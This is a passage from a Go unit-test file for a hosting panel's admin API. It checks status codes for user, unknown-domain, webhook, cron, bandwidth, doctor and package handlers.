	req := withAdminContext(httptest.NewRequest("DELETE", "/api/v1/auth/users/admin", nil))
	req.SetPathValue("username", "admin")
	s.handleUserDeleteAuth(rec, req)
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestUserDeleteAuthSelf(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("DELETE", "/api/v1/auth/users/admin", nil))
	req.SetPathValue("username", "admin")
	s.handleUserDeleteAuth(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestUserDeleteAuthForbidden(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withResellerContext(httptest.NewRequest("DELETE", "/api/v1/auth/users/admin", nil))
	req.SetPathValue("username", "admin")
	s.handleUserDeleteAuth(rec, req)
	if rec.Code != 403 {
		t.Errorf("status = %d, want 403", rec.Code)
	}
}

func TestUserDeleteAuthSuccess(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("DELETE", "/api/v1/auth/users/reseller", nil))
	req.SetPathValue("username", "reseller")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUserDeleteAuth(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestUserRegenerateAPIKeyNoMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/users/admin/apikey", nil))
	req.SetPathValue("username", "admin")
	s.handleUserRegenerateAPIKeyAuth(rec, req)
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestUserRegenerateAPIKeyForbidden(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withResellerContext(httptest.NewRequest("POST", "/api/v1/auth/users/admin/apikey", nil))
	req.SetPathValue("username", "admin")
	s.handleUserRegenerateAPIKeyAuth(rec, req)
	if rec.Code != 403 {
		t.Errorf("status = %d, want 403", rec.Code)
	}
}

func TestUserRegenerateAPIKeySuccess(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/users/admin/apikey", nil))
	req.SetPathValue("username", "admin")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUserRegenerateAPIKeyAuth(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestUserChangePasswordNoMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/users/admin/password", strings.NewReader(`{"new_password":"new"}`)))
	req.SetPathValue("username", "admin")
	s.handleUserChangePasswordAuth(rec, req)
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestUserChangePasswordAdmin(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	rec := httptest.NewRecorder()
	req := withAdminContext(httptest.NewRequest("POST", "/api/v1/auth/users/reseller/password", strings.NewReader(`{"new_password":"S3cure-Passw0rd!"}`)))
	req.SetPathValue("username", "reseller")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUserChangePasswordAuth(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
}

// =============================================================================
// Unknown domains handlers
// =============================================================================

func TestUnknownDomainsListNil(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleUnknownDomainsList(rec, httptest.NewRequest("GET", "/api/v1/unknown-domains", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestUnknownDomainsListWithTracker(t *testing.T) {
	s := testServer()
	s.SetUnknownHostTracker(router.NewUnknownHostTracker())
	rec := httptest.NewRecorder()
	s.handleUnknownDomainsList(rec, httptest.NewRequest("GET", "/api/v1/unknown-domains", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestUnknownDomainsBlockNoTracker(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/unknown-domains/evil.com/block", nil)
	req.SetPathValue("host", "evil.com")
	s.handleUnknownDomainsBlock(rec, req)
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

func TestUnknownDomainsBlockSuccess(t *testing.T) {
	s := testServer()
	s.SetUnknownHostTracker(router.NewUnknownHostTracker())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/unknown-domains/evil.com/block", nil)
	req.SetPathValue("host", "evil.com")
	s.handleUnknownDomainsBlock(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestUnknownDomainsUnblockNoTracker(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/unknown-domains/evil.com/unblock", nil)
	req.SetPathValue("host", "evil.com")
	s.handleUnknownDomainsUnblock(rec, req)
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

func TestUnknownDomainsUnblockSuccess(t *testing.T) {
	s := testServer()
	s.SetUnknownHostTracker(router.NewUnknownHostTracker())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/unknown-domains/evil.com/unblock", nil)
	req.SetPathValue("host", "evil.com")
	s.handleUnknownDomainsUnblock(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestUnknownDomainsDismissNoTracker(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/unknown-domains/evil.com", nil)
	req.SetPathValue("host", "evil.com")
	s.handleUnknownDomainsDismiss(rec, req)
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

func TestUnknownDomainsDismissSuccess(t *testing.T) {
	s := testServer()
	s.SetUnknownHostTracker(router.NewUnknownHostTracker())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/unknown-domains/evil.com", nil)
	req.SetPathValue("host", "evil.com")
	s.handleUnknownDomainsDismiss(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestUnknownDomainsAliasSuccess(t *testing.T) {
	s := testServer()
	tracker := router.NewUnknownHostTracker()
	tracker.Record("www.example.com")
	tracker.Block("www.example.com")
	s.SetUnknownHostTracker(tracker)

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/unknown-domains/www.example.com/alias", strings.NewReader(`{"domain":"example.com"}`))
	req.SetPathValue("host", "www.example.com")
	s.handleUnknownDomainsAlias(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
	if got := s.config.Domains[0].Aliases; len(got) != 0 {
		t.Fatalf("aliases = %#v, want none", got)
	}
	if len(s.config.Domains) != 2 {
		t.Fatalf("domains len = %d, want no separate www redirect domain", len(s.config.Domains))
	}
	if tracker.IsBlocked("www.example.com") {
		t.Fatal("redirected unknown host should be unblocked")
	}
	if got := tracker.List(); len(got) != 0 {
		t.Fatalf("unknown host should be dismissed, got %#v", got)
	}
}

func TestUnknownDomainsAliasTreatsSameSiteWWWAsPrimary(t *testing.T) {
	s := testServer()
	s.config.Domains[1].Aliases = []string{"www.example.com"}
	s.SetUnknownHostTracker(router.NewUnknownHostTracker())

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/unknown-domains/www.example.com/alias", strings.NewReader(`{"domain":"example.com"}`))
	req.SetPathValue("host", "www.example.com")
	s.handleUnknownDomainsAlias(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
	if len(s.config.Domains[0].Aliases) != 0 {
		t.Fatalf("target aliases = %#v, want none", s.config.Domains[0].Aliases)
	}
}

// =============================================================================
// Security stats handlers
// =============================================================================

func TestSecurityStatsNil(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleSecurityStats(rec, httptest.NewRequest("GET", "/api/v1/security/stats", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["total_blocked"] != float64(0) {
		t.Errorf("total_blocked = %v", body["total_blocked"])
	}
}

func TestSecurityStatsWithTracker(t *testing.T) {
	s := testServer()
	st := middleware.NewSecurityStats()
	s.SetSecurityStats(st)
	rec := httptest.NewRecorder()
	s.handleSecurityStats(rec, httptest.NewRequest("GET", "/api/v1/security/stats", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestSecurityBlockedNil(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleSecurityBlocked(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/security/blocked", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestSecurityBlockedWithTracker(t *testing.T) {
	s := testServer()
	st := middleware.NewSecurityStats()
	s.SetSecurityStats(st)
	rec := httptest.NewRecorder()
	s.handleSecurityBlocked(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/security/blocked", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

// =============================================================================
// MCP handlers
// =============================================================================

func TestMCPToolsNoServer(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleMCPTools(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/mcp/tools", nil)))
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

func TestMCPToolsWithServer(t *testing.T) {
	s := testServer()
	log := logger.New("error", "text")
	m := mcp.New(s.config, log, s.metrics)
	s.SetMCP(m)
	rec := httptest.NewRecorder()
	s.handleMCPTools(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/mcp/tools", nil)))
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestMCPCallNoServer(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleMCPCall(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/mcp/call", strings.NewReader(`{"name":"test","input":{}}`))))
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

func TestMCPCallBadJSON(t *testing.T) {
	s := testServer()
	log := logger.New("error", "text")
	m := mcp.New(s.config, log, s.metrics)
	s.SetMCP(m)
	rec := httptest.NewRecorder()
	s.handleMCPCall(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/mcp/call", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestMCPCallUnknownTool(t *testing.T) {
	s := testServer()
	log := logger.New("error", "text")
	m := mcp.New(s.config, log, s.metrics)
	s.SetMCP(m)
	rec := httptest.NewRecorder()
	s.handleMCPCall(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/mcp/call", strings.NewReader(`{"name":"nonexistent","input":{}}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// Bandwidth handlers
// =============================================================================

func TestBandwidthListNil(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleBandwidthList(rec, httptest.NewRequest("GET", "/api/v1/bandwidth", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestBandwidthListWithMgr(t *testing.T) {
	s := testServer()
	bw := bandwidth.NewManager(nil)
	s.SetBandwidthManager(bw)
	rec := httptest.NewRecorder()
	s.handleBandwidthList(rec, httptest.NewRequest("GET", "/api/v1/bandwidth", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestBandwidthGetNilMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/bandwidth/example.com", nil)
	req.SetPathValue("host", "example.com")
	s.handleBandwidthGet(rec, req)
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

func TestBandwidthGetNotFound(t *testing.T) {
	s := testServer()
	bw := bandwidth.NewManager(nil)
	s.SetBandwidthManager(bw)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/bandwidth/nonexistent.com", nil)
	req.SetPathValue("host", "nonexistent.com")
	s.handleBandwidthGet(rec, req)
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestBandwidthResetNilMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/bandwidth/example.com/reset", nil)
	req.SetPathValue("host", "example.com")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleBandwidthReset(rec, req)
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

func TestBandwidthResetSuccess(t *testing.T) {
	s := testServer()
	bw := bandwidth.NewManager(nil)
	s.SetBandwidthManager(bw)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/bandwidth/example.com/reset", nil)
	req.SetPathValue("host", "example.com")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleBandwidthReset(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

// =============================================================================
// Cron monitoring handlers
// =============================================================================

func TestCronMonitorListNil(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleCronMonitorList(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/cron/monitor", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestCronMonitorDomainNil(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/cron/monitor/example.com", nil)
	req.SetPathValue("host", "example.com")
	s.handleCronMonitorDomain(rec, withAdminContext(req))
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

func TestCronMonitorDomainWithMonitor(t *testing.T) {
	s := testServer()
	cm := cronjob.NewMonitor("")
	s.SetCronMonitor(cm)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/cron/monitor/example.com", nil)
	req.SetPathValue("host", "example.com")
	s.handleCronMonitorDomain(rec, withAdminContext(req))
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestCronExecuteBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleCronExecute(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/cron/execute", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestCronExecuteMissingFields(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleCronExecute(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/cron/execute", strings.NewReader(`{"domain":"test.com"}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestCronExecuteNoMonitor(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleCronExecute(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/cron/execute", strings.NewReader(`{"domain":"test.com","command":"echo hi"}`))))
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

func TestCronExecuteSuccess(t *testing.T) {
	s := testServer()
	cm := cronjob.NewMonitor("")
	s.SetCronMonitor(cm)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/cron/execute", strings.NewReader(`{"domain":"test.com","schedule":"* * * * *","command":"echo hi"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleCronExecute(rec, withAdminContext(req))
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

// =============================================================================
// Webhook handlers
// =============================================================================

func TestWebhookListEmpty(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleWebhookList(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/webhooks", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestWebhookCreateBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleWebhookCreate(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/webhooks", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestWebhookCreateMissingURL(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleWebhookCreate(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/webhooks", strings.NewReader(`{"events":["test"]}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestWebhookCreateInvalidURL(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleWebhookCreate(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/webhooks", strings.NewReader(`{"url":"ftp://invalid"}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestWebhookCreateSuccess(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/webhooks", strings.NewReader(`{"url":"https://example.com/hook","events":["domain.add"]}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleWebhookCreate(rec, withAdminContext(req))
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200, body: %s", rec.Code, rec.Body.String())
	}
	if len(s.config.Global.Webhooks) != 1 {
		t.Errorf("webhooks count = %d, want 1", len(s.config.Global.Webhooks))
	}
}

func TestWebhookDeleteBadID(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/webhooks/abc", nil)
	req.SetPathValue("id", "abc")
	s.handleWebhookDelete(rec, withAdminContext(req))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestWebhookDeleteNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/webhooks/5", nil)
	req.SetPathValue("id", "5")
	s.handleWebhookDelete(rec, withAdminContext(req))
	if rec.Code != 404 {
		t.Errorf("status = %d, want 404", rec.Code)
	}
}

func TestWebhookDeleteSuccess(t *testing.T) {
	s := testServer()
	s.config.Global.Webhooks = []config.WebhookConfig{
		{URL: "https://example.com/hook", Enabled: true},
	}
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("DELETE", "/api/v1/webhooks/0", nil)
	req.SetPathValue("id", "0")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleWebhookDelete(rec, withAdminContext(req))
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
	if len(s.config.Global.Webhooks) != 0 {
		t.Errorf("webhooks count = %d, want 0", len(s.config.Global.Webhooks))
	}
}

func TestWebhookTestNoMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleWebhookTest(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/webhooks/test", strings.NewReader(`{"url":"https://example.com"}`))))
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

func TestWebhookTestMissingURL(t *testing.T) {
	s := testServer()
	s.SetWebhookManager(webhook.NewManager("", logger.New("error", "text")))
	rec := httptest.NewRecorder()
	s.handleWebhookTest(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/webhooks/test", strings.NewReader(`{}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestWebhookTestSuccess(t *testing.T) {
	s := testServer()
	s.SetWebhookManager(webhook.NewManager("", logger.New("error", "text")))
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/webhooks/test", strings.NewReader(`{"url":"https://example.com/hook"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleWebhookTest(rec, withAdminContext(req))
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestWebhookTestBadJSON(t *testing.T) {
	s := testServer()
	s.SetWebhookManager(webhook.NewManager("", logger.New("error", "text")))
	rec := httptest.NewRecorder()
	s.handleWebhookTest(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/webhooks/test", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// Domain debug handler
// =============================================================================

func TestDomainDebugNotFound(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/domains/nonexistent.com/debug", nil)
	req.SetPathValue("host", "nonexistent.com")
	s.handleDomainDebug(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["configured"] != false {
		t.Error("should not be configured")
	}
}

func TestDomainDebugFound(t *testing.T) {
	s, root := testServerWithRoot(t)
	// Create a file in root
	os.WriteFile(filepath.Join(root, "index.html"), []byte("<html></html>"), 0644)

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/domains/example.com/debug", nil)
	req.SetPathValue("host", "example.com")
	s.handleDomainDebug(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["configured"] != true {
		t.Error("should be configured")
	}
	if body["root_exists"] != true {
		t.Error("root should exist")
	}
}

func TestDomainDebugRootNotExist(t *testing.T) {
	s := testServer()
	s.config.Domains = []config.Domain{
		{Host: "ghost.com", Type: "static", Root: "/this/path/definitely/does/not/exist/anywhere/12345"},
	}
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/domains/ghost.com/debug", nil)
	req.SetPathValue("host", "ghost.com")
	s.handleDomainDebug(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["root_exists"] != false {
		t.Error("root should not exist")
	}
}

func TestDomainDebugEmptyRoot(t *testing.T) {
	s := testServer()
	s.config.Domains = []config.Domain{
		{Host: "noroot.com", Type: "static", Root: ""},
	}
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/domains/noroot.com/debug", nil)
	req.SetPathValue("host", "noroot.com")
	s.handleDomainDebug(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

// =============================================================================
// System resources handler
// =============================================================================

func TestSystemResources(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleSystemResources(rec, httptest.NewRequest("GET", "/api/v1/system/resources", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["cpus"] == nil {
		t.Error("cpus should be present")
	}
}

// =============================================================================
// Server IPs handler
// =============================================================================

func TestServerIPs(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleServerIPs(rec, httptest.NewRequest("GET", "/api/v1/system/ips", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

// =============================================================================
// Stats domains handler
// =============================================================================

func TestStatsDomains(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleStatsDomains(rec, httptest.NewRequest("GET", "/api/v1/stats/domains", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

// =============================================================================
// Doctor handlers
// =============================================================================

func TestDoctorHandler(t *testing.T) {
	oldDoctorRun := doctorRun
	doctorRun = func(doctor.Options) *doctor.Report {
		return &doctor.Report{Summary: "test", Checks: []doctor.Check{{Name: "test", Status: doctor.StatusOK}}}
	}
	t.Cleanup(func() { doctorRun = oldDoctorRun })

	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDoctor(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/doctor", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestDoctorFixHandler(t *testing.T) {
	oldDoctorRun := doctorRun
	doctorRun = func(doctor.Options) *doctor.Report {
		return &doctor.Report{Summary: "test", Checks: []doctor.Check{{Name: "test", Status: doctor.StatusFixed}}}
	}
	t.Cleanup(func() { doctorRun = oldDoctorRun })

	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/doctor/fix", nil)
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleDoctorFix(rec, withAdminContext(req))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

// =============================================================================
// Package list handler
// =============================================================================

func TestPackageList(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handlePackageList(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/packages", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var result struct {
		Items []PackageInfo `json:"items"`
		Total int           `json:"total"`
	}
	json.Unmarshal(rec.Body.Bytes(), &result)
	if len(result.Items) == 0 {
		t.Error("packages should not be empty")
	}
}

func TestPackageListIncludesCacheBackends(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handlePackageList(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/packages", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var result struct {
		Items []PackageInfo `json:"items"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &result); err != nil {
		t.Fatal(err)
	}
	seen := map[string]PackageInfo{}
	for _, item := range result.Items {
		seen[item.ID] = item
	}
	for _, id := range []string{"redis", "memcached"} {
		item, ok := seen[id]
		if !ok {
			t.Fatalf("package %q not listed", id)
		}
		if item.Category != "Performance" {
			t.Fatalf("package %q category = %q, want Performance", id, item.Category)
		}
		if !item.CanRemove {
			t.Fatalf("package %q should be removable", id)
		}
	}
}

func TestPackageListIncludesDockerCompose(t *testing.T) {
	s := testServer()
	calls := stubPackageExec(t)
	rec := httptest.NewRecorder()
	s.handlePackageList(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/packages", nil)))
	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d", rec.Code)
	}
	var result struct {
		Items []PackageInfo `json:"items"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &result); err != nil {
		t.Fatal(err)
	}
	seen := map[string]PackageInfo{}
	for _, item := range result.Items {
		seen[item.ID] = item
	}
	item, ok := seen["docker-compose"]
	if !ok {
		t.Fatalf("docker-compose package not listed")
	}
	if item.Category != "Infrastructure" || !item.Required || item.CanRemove {
		t.Fatalf("unexpected docker-compose metadata: %#v", item)
	}
	if !item.Installed || item.Version == "" {
		t.Fatalf("docker-compose detection should use docker compose version: %#v", item)
	}
	if !packageCallsContain(calls, "docker", "compose version") {
		t.Fatalf("docker compose version probe was not called: %#v", *calls)
	}
}

func TestPackageInstallBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handlePackageInstall(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/packages/install", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestPackageInstallUnknown(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/packages/install", strings.NewReader(`{"id":"nonexistent"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handlePackageInstall(rec, withAdminContext(req))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestPackageInstallCannotRemoveRequired(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/packages/install", strings.NewReader(`{"id":"curl","action":"remove"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.handlePackageInstall(rec, withAdminContext(req))
	if rec.Code != 403 {
		t.Errorf("status = %d, want 403", rec.Code)
	}
}

func TestPackageInstallRequiresAdmin(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/packages/install", strings.NewReader(`{"id":"redis"}`))
	s.handlePackageInstall(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Errorf("status = %d, want 403", rec.Code)
	}
}

type packageExecCall struct {
	Name string
	Args []string
}

func TestPackageExecHelperProcess(t *testing.T) {
	helperIdx := -1
	for i, arg := range os.Args {
		if arg == "--package-exec-helper" {
			helperIdx = i
			break
		}
	}
	if helperIdx < 0 {
		return
	}
	if helperIdx+1 < len(os.Args) && os.Args[helperIdx+1] == "fail" {
		fmt.Fprintln(os.Stderr, "forced package command failure")
		os.Exit(42)
	}
	if len(os.Args) > 0 {
		fmt.Fprintln(os.Stdout, "package helper ok")
	}
	os.Exit(0)
}

func stubPackageExec(t *testing.T, failNames ...string) *[]packageExecCall {
	t.Helper()
	fail := map[string]bool{}
	for _, name := range failNames {
		fail[name] = true
	}
	var mu sync.Mutex
	calls := []packageExecCall{}
	restore := setSystemExecCommand(func(name string, args ...string) *exec.Cmd {
		mu.Lock()
